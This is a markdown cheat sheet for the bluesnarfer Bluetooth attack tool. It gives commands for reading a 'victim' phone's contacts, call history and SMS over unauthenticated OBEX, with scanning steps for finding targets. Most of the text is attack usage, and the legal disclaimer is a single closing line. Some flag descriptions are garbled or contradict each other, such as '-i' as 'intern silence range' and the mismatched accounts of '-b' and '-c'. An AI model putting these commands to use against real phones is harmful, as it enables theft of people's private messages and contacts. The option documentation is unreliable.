# Introduction
+ bluesnarfer lets you discreetly retrieve a victim's phonebook, recent calls or SMS using the classic OBEX Bluetooth vulnerability.
+ Exploits older "Bluetooth mobile" devices that accept unauthenticated OBEX connections (no pairing required).
+ Typically run against a phone discovered with `btscanner`/`hcitool scan` once its MAC is known.

# Commands
1. **List the first 20 entries of the victim's phone book:**
```bash
$ bluesnarfer -r 1-20 -h <MAC>
```
+ `-r` is the range of pb entries, `-h` the remote Bluetooth MAC address.

2. **Dump all contacts and call log:**
```bash
$ bluesnarfer -b 25-50 -h 00:11:22:33:44:55
$ bluesnarfer -c 0-99 -h 00:11:22:33:44:55
```
+ `-b` reads a range of entries, `-c` reads the call-history logs.

3. **Read SMS / other OBEX targets:**
```bash
$ bluesnarfer -r 1-10 -h 00:11:22:33:44:55 -f
```

## Options
+ *-r*   : range of phonebook entries to read (e.g. 1-20)
+ *-b*   : range of contacts to grab (variant of -r for user's phonebook)
+ *-c*   : read call log entries in the given range
+ *-h*   : target device Bluetooth MAC address
+ *-i*   : intern silence range (alternate obex target)
+ *-l*   : list the target's resources (brand capabilities)

# Notes
+ On Kali: `apt install bluesnarfer`.
+ On Arch: install via AUR (build against the old BlueZ headers if patched).
+ Modern phones with post-2010 Bluetooth stacks are generally not susceptible — it hits older Symbian/J2ME era handsets.
+ Pair it with `hcitool scan` or `btscanner` to first grab discoverable MACs, then try `bluesnarfer -r 1-1` as the probe.
+ Only run this against devices you're authorized to test; reading SMS/address books without consent is illegal.
